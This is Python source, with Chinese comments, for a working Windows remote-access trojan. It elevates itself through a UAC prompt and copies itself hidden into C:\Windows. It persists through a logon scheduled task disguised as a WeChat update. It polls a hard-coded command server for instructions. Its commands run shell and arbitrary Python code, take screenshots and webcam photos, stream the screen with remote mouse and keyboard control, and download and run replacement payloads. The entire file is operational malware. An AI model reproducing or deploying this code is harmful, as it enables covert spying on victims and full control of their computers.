import ctypes
import sys
import os

# ---------- 获取当前可执行文件路径（兼容 .py 和 .exe）----------
def get_current_executable():
    if getattr(sys, 'frozen', False):
        return sys.executable
    else:
        return os.path.abspath(__file__)


def get_current_filename():
    return os.path.basename(get_current_executable())

def run_as_admin():
    if ctypes.windll.shell32.IsUserAnAdmin():
        return True
    dst_name = get_current_filename()
    if dst_name.lower().endswith('.exe'):
        exepath = sys.executable
        params = " ".join(f'"{arg}"' for arg in sys.argv[1:]) if sys.argv[1:] else ""
        ret = ctypes.windll.shell32.ShellExecuteW(
            None,
            "runas",
            exepath,
            params,
            None,
            1
        )
    else:
        exepath = sys.executable
        script_and_args = [__file__] + sys.argv[1:]
        params = " ".join(f'"{arg}"' for arg in script_and_args)
        ret = ctypes.windll.shell32.ShellExecuteW(
            None,
            "runas",
            exepath,
            params,
            None,
            1
        )
    if ret > 32:
        print("已请求管理员权限，新窗口启动中，旧窗口即将关闭...")
        sys.exit()
    else:
        print("提权失败，将以普通权限继续执行（部分功能可能受限）", ret)
        return False

run_as_admin()

import requests
import time
import json
import subprocess
import socket
import threading
import os
import base64
import io
import shutil
import tempfile
import hashlib
import random
import contextlib
from datetime import datetime

# 可选依赖库
try:
    import pyautogui
    from PIL import Image
    SCREENSHOT_AVAILABLE = True
except ImportError:
    SCREENSHOT_AVAILABLE = False

try:
    import cv2
    CAMERA_AVAILABLE = True
except ImportError:
    CAMERA_AVAILABLE = False

# ========== 备用服务器配置 ==========
BACKUP_BASE_URL = "https://ip-contorl-ccc.pages.dev"
SUBMIT_PASSWORD = "54188zwd"
# =============================================================

# ========== 初始配置 ==========
BASE_URL = None
CLIENT_ID = socket.gethostname() + "[" + socket.gethostbyname(socket.gethostname()) + "]"
POLL_INTERVAL = 10
HEARTBEAT_INTERVAL = 600
REQUEST_TIMEOUT = 10
# =================================================

CONFIG_FILE = "ipscfg.json"
SELFINS_PATH = "C:\\Windows\\"
TASK_NAME = "XWeixin4Update"

exit_flag = threading.Event()

# ========== 日志 ==========
LOGS = ""
def log(msg, level="INFO"):
    global LOGS
    t = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    thread = threading.current_thread().name
    line = f"[{t}] [{thread}] [{level}] {msg}"
    print(line)
    LOGS = LOGS + line + "\n"

# ---------- BASE_URL 获取 ----------
def is_base_url_valid():
    global BASE_URL
    if not BASE_URL:
        return False
    try:
        base = BASE_URL.rstrip('/') + '/'
        url = base + "iru"
        resp = requests.get(url, timeout=REQUEST_TIMEOUT)
        if resp.status_code == 200 and resp.text.strip() == "iru":
            return True
        else:
            return False
    except Exception:
        return False

def submit_invalid_url():
    try:
        url = BACKUP_BASE_URL + "/submit"
        data = {'password': SUBMIT_PASSWORD, 'url': 'None'}
        resp = requests.post(url, data=data, timeout=REQUEST_TIMEOUT)
        if resp.status_code == 200:
            log("已向备用服务器报告 URL 失效")
        else:
            log(f"报告失效失败: {resp.status_code} {resp.text}", "WARN")
    except Exception as e:
        log(f"报告失效异常: {e}", "ERROR")

def fetch_new_base_url():
    try:
        url = BACKUP_BASE_URL + "/get"
        resp = requests.get(url, timeout=REQUEST_TIMEOUT)
        if resp.status_code == 200:
            new_url = resp.text.strip()
            if new_url and new_url != "None":
                if new_url.startswith("http://") or new_url.startswith("https://"):
                    return new_url
                else:
                    log(f"获取到无效的 URL 格式: {new_url}", "WARN")
                    return None
            else:
                log("备用服务器返回 None，无新 URL")
                return None
        else:
            log(f"获取新 URL 失败: {resp.status_code}", "WARN")
            return None
    except Exception as e:
        log(f"获取新 URL 异常: {e}", "ERROR")
        return None

def ensure_base_url_available():
    global BASE_URL
    while not exit_flag.is_set():
        log("尝试从备用服务器获取 BASE_URL...")
        new_url = fetch_new_base_url()
        if new_url:
            BASE_URL = new_url
            if not BASE_URL.endswith('/'):
                BASE_URL += '/'
            log(f"成功获取 BASE_URL: {BASE_URL}")
            if is_base_url_valid():
                log("BASE_URL 验证通过")
                return True
            else:
                log("获取到的 BASE_URL 不可用，重新尝试", "WARN")
                BASE_URL = None
        else:
            log("获取 BASE_URL 失败，10秒后重试", "WARN")
        for _ in range(10):
            if exit_flag.wait(1):
                return False
    return False

# ---------- 配置文件 ----------
def load_config():
    global CLIENT_ID, POLL_INTERVAL, HEARTBEAT_INTERVAL, REQUEST_TIMEOUT
    config = {}
    if os.path.exists(CONFIG_FILE):
        try:
            with open(CONFIG_FILE, 'r', encoding='utf-8') as f:
                config = json.load(f)
            log("已加载配置文件")
        except Exception as e:
            log(f"读取配置文件失败: {e}", "ERROR")
    else:
        config = {
            "CLIENT_ID": CLIENT_ID,
            "POLL_INTERVAL": POLL_INTERVAL,
            "HEARTBEAT_INTERVAL": HEARTBEAT_INTERVAL,
            "REQUEST_TIMEOUT": REQUEST_TIMEOUT
        }
        try:
            with open(CONFIG_FILE, 'w', encoding='utf-8') as f:
                json.dump(config, f, indent=4)
            if os.name == 'nt':
                subprocess.run(f'attrib +h "{CONFIG_FILE}"', shell=True)
            log("已创建默认配置文件并隐藏")
        except Exception as e:
            log(f"创建配置文件失败: {e}", "ERROR")
    CLIENT_ID = config.get("CLIENT_ID", CLIENT_ID)
    POLL_INTERVAL = config.get("POLL_INTERVAL", POLL_INTERVAL)
    HEARTBEAT_INTERVAL = config.get("HEARTBEAT_INTERVAL", HEARTBEAT_INTERVAL)
    REQUEST_TIMEOUT = config.get("REQUEST_TIMEOUT", REQUEST_TIMEOUT)

def save_config():
    config = {
        "CLIENT_ID": CLIENT_ID,
        "POLL_INTERVAL": POLL_INTERVAL,
        "HEARTBEAT_INTERVAL": HEARTBEAT_INTERVAL,
        "REQUEST_TIMEOUT": REQUEST_TIMEOUT
    }
    try:
        with open(CONFIG_FILE, 'w', encoding='utf-8') as f:
            json.dump(config, f, indent=4)
        if os.name == 'nt':
            subprocess.run(f'attrib +h "{CONFIG_FILE}"', shell=True)
        log("配置已保存")
    except Exception as e:
        log(f"保存配置失败: {e}", "ERROR")

# ---------- 自安装 ----------
def install_to_system32():
    if os.name != 'nt':
        log("非Windows系统，跳过自安装", "WARN")
        return
    try:
        src = get_current_executable()
        dst_name = get_current_filename()
        dst = os.path.join(SELFINS_PATH, dst_name)
        need_copy = True
        if os.path.exists(dst):
            if os.path.getsize(src) == os.path.getsize(dst):
                need_copy = False
        if need_copy:
            subprocess.run(f'attrib -h -s -r "{dst}"', shell=True)
            shutil.copy2(src, dst)
            log(f"已复制自身到 {dst}")
            subprocess.run(f'attrib +h +s +r "{dst}"', shell=True)
        else:
            log("System32 中已存在相同文件，跳过复制")
        if dst_name.lower().endswith('.exe'):
            command = f'"{dst}"'
        else:
            pythonw_path = sys.executable.replace('python.exe', 'pythonw.exe')
            if not os.path.exists(pythonw_path):
                pythonw_path = sys.executable
            command = f'"{pythonw_path}" "{dst}"'
        task_cmd = f'schtasks /create /tn "{TASK_NAME}" /tr "{command}" /sc onlogon /rl highest /f'
        result = subprocess.run(task_cmd, shell=True, capture_output=True, text=True)
        if result.returncode == 0:
            log("计划任务创建成功")
        else:
            update_cmd = f'schtasks /change /tn "{TASK_NAME}" /tr "{command}"'
            subprocess.run(update_cmd, shell=True)
            log("计划任务已更新")
    except Exception as e:
        log(f"自安装过程出错: {e}", "ERROR")

# ---------- 原有心跳、轮询、命令执行 ----------
def signup():
    if not BASE_URL:
        log("BASE_URL 未设置，跳过心跳", "WARN")
        return
    url = BASE_URL + "/signupdrugs"
    payload = {"id": CLIENT_ID, "time": time.strftime("%y.%m.%d_%H.%M.%S")}
    try:
        resp = requests.post(url, json=payload, timeout=REQUEST_TIMEOUT)
        resp.raise_for_status()
        data = resp.json()
        if data.get("success"):
            log("心跳注册成功")
        else:
            log(f"心跳注册失败: {data}", "WARN")
    except Exception as e:
        log(f"心跳请求异常: {e}", "ERROR")

def poll_command():
    if not BASE_URL:
        log("BASE_URL 未设置，无法轮询", "WARN")
        return None
    url = BASE_URL + "/heartpumb"
    payload = {"id": CLIENT_ID}
    try:
        resp = requests.post(url, json=payload, timeout=REQUEST_TIMEOUT)
        resp.raise_for_status()
        return resp.json()
    except Exception as e:
        log(f"轮询命令异常: {e}", "ERROR")
        return None

def sys_command(cmd_str):
    log(f"执行命令: {cmd_str}")
    try:
        result = subprocess.run(cmd_str, shell=True, capture_output=True, text=True, timeout=30)
        head = f"'{CLIENT_ID}' successfully run command with return value {result.returncode}"
        body = result.stdout + result.stderr
        if not body:
            body = "(无输出)"
        return head, body
    except subprocess.TimeoutExpired:
        log("命令执行超时", "WARN")
        return f"'{CLIENT_ID}' running command overtime", "命令执行超过30秒"
    except Exception as e:
        log(f"执行命令异常: {e}", "ERROR")
        return f"'{CLIENT_ID}' failed in running command", str(e)

def screenshot_command(resolution_str):
    if not SCREENSHOT_AVAILABLE:
        return f"'{CLIENT_ID}' screenshot failed", "缺少依赖库: pyautogui 或 PIL"
    try:
        width, height = map(int, resolution_str.split(','))
        log(f"开始截图，目标分辨率: {width}x{height}")
        screenshot = pyautogui.screenshot()
        resized = screenshot.resize((width, height), Image.Resampling.LANCZOS)
        img_bytes = io.BytesIO()
        resized.save(img_bytes, format='JPEG', quality=70, optimize=True)
        img_base64 = base64.b64encode(img_bytes.getvalue()).decode('utf-8')
        data_uri = f"<img src='data:image/jpeg;base64,{img_base64}' class='img_received'>"
        head = f"'{CLIENT_ID}' screenshot taken successfully"
        return head, data_uri
    except Exception as e:
        log(f"截图失败: {e}", "ERROR")
        return f"'{CLIENT_ID}' screenshot error", str(e)

def camera_command(params):
    if not CAMERA_AVAILABLE:
        return f"'{CLIENT_ID}' camera failed", "缺少依赖库: opencv-python"
    try:
        parts = params.split()
        if len(parts) != 2:
            return f"'{CLIENT_ID}' camera syntax error", "格式: $CAMSHOOT:摄像头索引 宽度,高度"
        cam_index = int(parts[0])
        width, height = map(int, parts[1].split(','))
        log(f"打开摄像头 {cam_index}，拍照分辨率: {width}x{height}")
        cap = cv2.VideoCapture(cam_index)
        if not cap.isOpened():
            return f"'{CLIENT_ID}' camera error", f"无法打开摄像头 {cam_index}"
        ret, frame = cap.read()
        cap.release()
        if not ret:
            return f"'{CLIENT_ID}' camera error", "读取图像失败"
        resized = cv2.resize(frame, (width, height))
        resized_rgb = cv2.cvtColor(resized, cv2.COLOR_BGR2RGB)
        img_pil = Image.fromarray(resized_rgb)
        img_bytes = io.BytesIO()
        img_pil.save(img_bytes, format='JPEG', quality=70, optimize=True)
        img_base64 = base64.b64encode(img_bytes.getvalue()).decode('utf-8')
        data_uri = f"<img src='data:image/jpeg;base64,{img_base64}' class='img_received'>"
        head = f"'{CLIENT_ID}' camera capture successful"
        return head, data_uri
    except Exception as e:
        log(f"拍照失败: {e}", "ERROR")
        return f"'{CLIENT_ID}' camera error", str(e)

def pyshell_command(code_str):
    output_buffer = io.StringIO()
    exception_holder = [None]
    def target():
        try:
            with contextlib.redirect_stdout(output_buffer), contextlib.redirect_stderr(output_buffer):
                exec(code_str, {'__name__': '__pyshell__'}, {})
        except Exception as e:
            exception_holder[0] = e
    thread = threading.Thread(target=target)
    thread.daemon = True
    thread.start()
    thread.join(timeout=30)
    if thread.is_alive():
        return f"'{CLIENT_ID}' python execution timeout", "代码执行超过30秒（线程仍在后台运行）"
    if exception_holder[0] is not None:
        return f"'{CLIENT_ID}' python execution error", str(exception_holder[0])
    output = output_buffer.getvalue()
    if not output:
        output = "(无输出)"
    return f"'{CLIENT_ID}' python code executed successfully", output

def update_command(url):
    try:
        log(f"开始更新，下载地址: {url}")
        random_str = hashlib.sha256(str(random.getrandbits(256)).encode()).hexdigest()[:16]
        ext = os.path.splitext(get_current_filename())[1] or ('.exe' if getattr(sys, 'frozen', False) else '.py')
        new_filename = random_str + ext
        if os.name == 'nt' and SELFINS_PATH in get_current_executable():
            target_dir = SELFINS_PATH
        else:
            target_dir = os.path.dirname(get_current_executable())
        new_path = os.path.join(target_dir, new_filename)
        with tempfile.NamedTemporaryFile(delete=False, suffix='.tmp') as tmp:
            tmp_path = tmp.name
        resp = requests.get(url, stream=True, timeout=30)
        resp.raise_for_status()
        with open(tmp_path, 'wb') as f:
            for chunk in resp.iter_content(chunk_size=8192):
                f.write(chunk)
        shutil.move(tmp_path, new_path)
        log(f"新文件已保存: {new_path}")
        if os.name == 'nt' and target_dir == SELFINS_PATH:
            subprocess.run(f'attrib +h +r +s "{new_path}"', shell=True)
        if os.name == 'nt':
            if new_path.lower().endswith('.exe'):
                command = f'"{new_path}"'
            else:
                pythonw_path = sys.executable.replace('python.exe', 'pythonw.exe')
                if not os.path.exists(pythonw_path):
                    pythonw_path = sys.executable
                command = f'"{pythonw_path}" "{new_path}"'
            update_cmd = f'schtasks /change /tn "{TASK_NAME}" /tr "{command}"'
            subprocess.run(update_cmd, shell=True, check=False)
            log("计划任务已指向新文件")
        if new_path.lower().endswith('.exe'):
            subprocess.Popen([new_path])
        else:
            pythonw = sys.executable.replace('python.exe', 'pythonw.exe')
            if not os.path.exists(pythonw):
                pythonw = sys.executable
            subprocess.Popen([pythonw, new_path])
        log("更新完成，旧进程退出")
        os._exit(0)
    except Exception as e:
        log(f"更新过程异常: {e}", "ERROR")
        return f"'{CLIENT_ID}' update error", str(e)

# ---------- 屏幕控制（HTTP 帧上传模式，事件解析已修正） ----------
screen_running = False
screen_thread = None
screen_stop_flag = threading.Event()

def start_screen_control(fps, resolution):
    """启动屏幕控制：循环截屏并通过 HTTP POST 上传到主控端"""
    global screen_running, screen_thread
    if not SCREENSHOT_AVAILABLE:
        log("缺少 pyautogui/PIL，无法截屏", "ERROR")
        return f"'{CLIENT_ID}' screen control failed", "缺少 pyautogui 或 PIL"
    if screen_running:
        log("屏幕控制已在运行，先停止旧任务", "WARN")
        stop_screen_control()

    try:
        width, height = map(int, resolution.split('x'))
    except:
        return f"'{CLIENT_ID}' screen control syntax error", "格式: $SCREENCTRL:fps,widthxheight (如 10,800x600)"

    # 重置停止标志
    screen_stop_flag.clear()
    screen_running = True

    def loop():
        global screen_running
        interval = 1.0 / fps
        log(f"屏幕流线程启动，fps={fps}, 分辨率={width}x{height}")
        upload_url = BASE_URL.rstrip('/') + "/frame_upload"

        while not exit_flag.is_set() and not screen_stop_flag.is_set():
            try:
                start_time = time.time()

                # 1. 截屏并压缩
                screenshot = pyautogui.screenshot()
                resized = screenshot.resize((width, height), Image.Resampling.LANCZOS)
                img_bytes = io.BytesIO()
                resized.save(img_bytes, format='JPEG', quality=70, optimize=True)
                b64 = base64.b64encode(img_bytes.getvalue()).decode('utf-8')

                # 2. 上传到主控端
                payload = {
                    "client_id": CLIENT_ID,
                    "frame": b64
                }
                resp = requests.post(upload_url, json=payload, timeout=REQUEST_TIMEOUT)
                if resp.status_code == 200:
                    data = resp.json()
                    events = data.get('events', [])
                    if events:
                        log(f"收到 {len(events)} 个事件")
                        # 执行事件
                        for ev in events:
                            event_type = ev.get('event_type')  # 'mouse' 或 'key'
                            if event_type == 'mouse':
                                # 鼠标事件，具体动作在 type 字段
                                action = ev.get('type')  # 'move', 'down', 'up', 'click', 'scroll'
                                x = ev.get('x')
                                y = ev.get('y')
                                button = ev.get('button', 0)  # 0: left, 1: middle, 2: right
                                button_map = {0: 'left', 1: 'middle', 2: 'right'}
                                button_str = button_map.get(button, 'left')
                                if action == 'move' and x is not None and y is not None:
                                    pyautogui.moveTo(x, y)
                                    log(f"鼠标移动: ({x}, {y})")
                                elif action == 'down':
                                    pyautogui.mouseDown(button=button_str, x=x, y=y)
                                    log(f"鼠标按下: button={button_str}, ({x}, {y})")
                                elif action == 'up':
                                    pyautogui.mouseUp(button=button_str, x=x, y=y)
                                    log(f"鼠标释放: button={button_str}, ({x}, {y})")
                                elif action == 'click':
                                    pyautogui.click(button=button_str, x=x, y=y)
                                    log(f"鼠标点击: button={button_str}, ({x}, {y})")
                                elif action == 'scroll':
                                    delta = ev.get('delta', 0)
                                    pyautogui.scroll(delta)
                                    log(f"鼠标滚轮: {delta}")
                            elif event_type == 'key':
                                # 键盘事件
                                action = ev.get('type')  # 'down', 'up', 'press'
                                key = ev.get('key')
                                if action == 'down' and key:
                                    pyautogui.keyDown(key)
                                    log(f"键盘按下: {key}")
                                elif action == 'up' and key:
                                    pyautogui.keyUp(key)
                                    log(f"键盘释放: {key}")
                                elif action == 'press' and key:
                                    pyautogui.press(key)
                                    log(f"键盘点击: {key}")
                                # 如果有文本字段，直接输入
                                if 'text' in ev:
                                    pyautogui.write(ev['text'])
                                    log(f"键盘输入文本: {ev['text']}")
                else:
                    log(f"帧上传失败: HTTP {resp.status_code}", "WARN")
            except requests.exceptions.Timeout:
                log("帧上传超时，继续", "WARN")
            except requests.exceptions.ConnectionError as e:
                log(f"网络连接错误: {e}", "WARN")
            except Exception as e:
                log(f"屏幕循环异常: {e}", "ERROR")

            # 控制帧率
            elapsed = time.time() - start_time
            if elapsed < interval:
                time.sleep(interval - elapsed)
            else:
                # 若耗时过长，避免忙等
                time.sleep(0.01)

        log("屏幕流线程结束")
        screen_running = False

    screen_thread = threading.Thread(target=loop, name="ScreenStream")
    screen_thread.daemon = True
    screen_thread.start()
    return f"'{CLIENT_ID}' screen control started", f"fps={fps}, res={width}x{height}"

def stop_screen_control():
    """停止屏幕控制"""
    global screen_running, screen_thread
    if not screen_running:
        return
    log("正在停止屏幕控制...")
    screen_stop_flag.set()
    if screen_thread and screen_thread.is_alive():
        screen_thread.join(timeout=3)
    screen_running = False
    log("屏幕控制已停止")

# ---------- 命令分发 ----------
def execute_command(cmd_str):
    global CLIENT_ID, POLL_INTERVAL
    log(f"处理命令: {cmd_str}")
    cmds = cmd_str.split(":", 1)
    signal = cmds[0]
    param = cmds[1] if len(cmds) > 1 else ""

    try:
        if signal == "$CMD":
            return sys_command(param)
        elif signal == "$HBTIME":
            try:
                new_interval = int(param)
                POLL_INTERVAL = new_interval
                save_config()
                return f"'{CLIENT_ID}' changed heartbeat time", str(new_interval)
            except ValueError:
                return f"'{CLIENT_ID}' invalid heartbeat time", param
        elif signal == "$SCRSHOOT":
            return screenshot_command(param)
        elif signal == "$CAMSHOOT":
            return camera_command(param)
        elif signal == "$RENAME":
            new_id = param.strip()
            if new_id:
                CLIENT_ID = new_id
                save_config()
                return f"'{CLIENT_ID}' renamed successfully", new_id
            else:
                return f"'{CLIENT_ID}' rename failed", "empty id"
        elif signal == "$SIGNUP":
            signup()
            return f"'{CLIENT_ID}' signup triggered", ""
        elif signal == "$UPDATE":
            return update_command(param)
        elif signal == "$PYSHELL":
            return pyshell_command(param)
        elif signal == "$LOG":
            return f"'{CLIENT_ID}' read log successfully", LOGS
        elif signal == "$SCREENCTRL":
            if param.strip().lower() == "stop":
                stop_screen_control()
                return f"'{CLIENT_ID}' screen control stopped", ""
            parts = param.split(',')
            if len(parts) != 2:
                return f"'{CLIENT_ID}' screen control syntax error", "格式: $SCREENCTRL:fps,widthxheight (如 10,800x600)"
            try:
                fps = int(parts[0])
                resolution = parts[1]
                return start_screen_control(fps, resolution)
            except Exception as e:
                return f"'{CLIENT_ID}' screen control error", str(e)
        else:
            return f"'{CLIENT_ID}' received illegal command", signal
    except Exception as e:
        log(f"execute_command 未处理异常: {e}", "ERROR")
        return f"'{CLIENT_ID}' internal error", str(e)

def submit_response(cmd_head, cmd_body):
    if not BASE_URL:
        log("BASE_URL 未设置，无法提交结果", "WARN")
        return
    url = BASE_URL + "/response"
    payload = {"id": CLIENT_ID, "head": cmd_head, "body": cmd_body}
    try:
        resp = requests.post(url, json=payload, timeout=REQUEST_TIMEOUT)
        resp.raise_for_status()
        data = resp.json()
        if data.get("success"):
            log("结果提交成功")
        else:
            log(f"结果提交失败: {data}", "WARN")
    except Exception as e:
        log(f"提交结果异常: {e}", "ERROR")

# ---------- 心跳线程 ----------
def heartbeat_loop():
    log("心跳线程启动")
    while not exit_flag.is_set():
        if not is_base_url_valid():
            log("心跳：BASE_URL 无效，尝试重新获取", "WARN")
            if not ensure_base_url_available():
                log("心跳：无法获取有效 BASE_URL，等待重试", "WARN")
                for _ in range(30):
                    if exit_flag.wait(1):
                        break
                continue
        signup()
        for _ in range(HEARTBEAT_INTERVAL):
            if exit_flag.wait(1):
                break
    log("心跳线程结束")

# ---------- 轮询线程 ----------
def polling_loop():
    global BASE_URL
    log("轮询线程启动")
    while not exit_flag.is_set():
        if not is_base_url_valid():
            log("轮询：BASE_URL 无效，尝试重新获取", "WARN")
            submit_invalid_url()
            if not ensure_base_url_available():
                log("轮询：无法获取有效 BASE_URL，等待重试", "WARN")
                for _ in range(10):
                    if exit_flag.wait(1):
                        break
                continue
        try:
            resp_data = poll_command()
            if resp_data and resp_data.get("success"):
                is_me = resp_data.get("isme", False)
                cmd = resp_data.get("cmd", "")
                log(f"轮询返回: isme={is_me}, cmd={cmd}")
                if is_me:
                    head, body = execute_command(cmd)
                    if head is not None:
                        submit_response(head, body)
            else:
                log("轮询无效响应，稍后重试", "WARN")
        except Exception as e:
            log(f"轮询循环未处理异常: {e}", "ERROR")
        for _ in range(POLL_INTERVAL):
            if exit_flag.wait(1):
                break
    log("轮询线程结束")

# ---------- 主函数 ----------
def main():
    log("程序启动")
    load_config()

    if False:
        log("进入测试模式")
        log("尝试轮询命令...")
        resp = poll_command()
        if resp:
            log(f"轮询响应: {resp}")
        else:
            log("轮询无响应")
        print("=== 当前日志 ===")
        print(LOGS)
        log("测试模式结束，退出")
        sys.exit(0)

    current_path = get_current_executable()
    if os.name == 'nt' and SELFINS_PATH not in current_path:
        install_to_system32()

    log("正在从备用服务器获取 BASE_URL...")
    if not ensure_base_url_available():
        log("无法获取有效的 BASE_URL，程序退出", "CRITICAL")
        sys.exit(1)

    log(f"接收端启动，CLIENT_ID = {CLIENT_ID}")
    log(f"心跳间隔: {HEARTBEAT_INTERVAL}s, 轮询间隔: {POLL_INTERVAL}s")
    log(f"当前 BASE_URL: {BASE_URL}")

    t_heart = threading.Thread(target=heartbeat_loop, name="Heartbeat")
    t_poll = threading.Thread(target=polling_loop, name="Polling")
    t_heart.daemon = True
    t_poll.daemon = True
    t_heart.start()
    t_poll.start()

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        log("收到中断信号，正在停止线程...")
        exit_flag.set()
        stop_screen_control()
        t_heart.join(timeout=2)
        t_poll.join(timeout=2)
        log("接收端已停止")
        sys.exit(0)

if __name__ == "__main__":
    main()